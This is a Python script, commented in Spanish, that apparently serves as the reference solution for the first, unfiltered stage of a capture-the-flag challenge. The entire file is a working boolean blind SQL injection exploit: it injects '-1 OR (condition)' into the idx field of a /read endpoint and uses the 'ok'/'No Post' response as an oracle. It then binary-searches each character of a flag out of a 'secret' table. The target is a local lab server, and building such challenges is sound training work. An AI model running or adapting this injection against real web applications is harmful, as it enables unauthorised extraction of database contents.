#!/usr/bin/env python3
"""Exploit de referencia -- ETAPA A (sin filtro).

Inyeccion SQL ciega booleana. El oraculo es el endpoint /read:

    idx = -1 OR (<condicion>)

  -> Si <condicion> es verdadera, "-1 OR verdadero" hace que la consulta
     devuelva TODAS las filas  => respuesta {"message":"ok", ...}
  -> Si es falsa, queda "idx=-1" que no existe => {"message":"No Post"}

Con ese unico bit (hay filas / no hay filas) se extrae el flag, que esta en la
tabla conocida `secret`, caracter por caracter con busqueda binaria sobre ASCII.

Uso:  python3 solve.py [http://127.0.0.1:8010]
"""
import sys
import requests

URL = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8010"


def oracle(cond: str) -> bool:
    """True si la condicion SQL inyectada es verdadera."""
    payload = f"-1 OR ({cond})"
    r = requests.post(f"{URL}/read", data={"idx": payload}).json()
    return r.get("message") != "No Post"


def find_length(expr: str) -> int:
    """Longitud de la cadena que devuelve `expr` (busqueda incremental)."""
    n = 0
    while True:
        if oracle(f"length(({expr}))={n}"):
            return n
        n += 1


def extract(expr: str, length: int) -> str:
    """Extrae la cadena caracter por caracter con busqueda binaria."""
    out = ""
    for i in range(1, length + 1):
        lo, hi = 32, 126
        while lo < hi:
            mid = (lo + hi) // 2
            if oracle(f"ascii(substr(({expr}),{i},1))>{mid}"):
                lo = mid + 1
            else:
                hi = mid
        out += chr(lo)
        print(f"\r[{i}/{length}] {out}", end="", flush=True)
    print()
    return out


if __name__ == "__main__":
    expr = "SELECT flag FROM secret"
    n = find_length(expr)
    print("longitud del flag:", n)
    print("FLAG:", extract(expr, n))
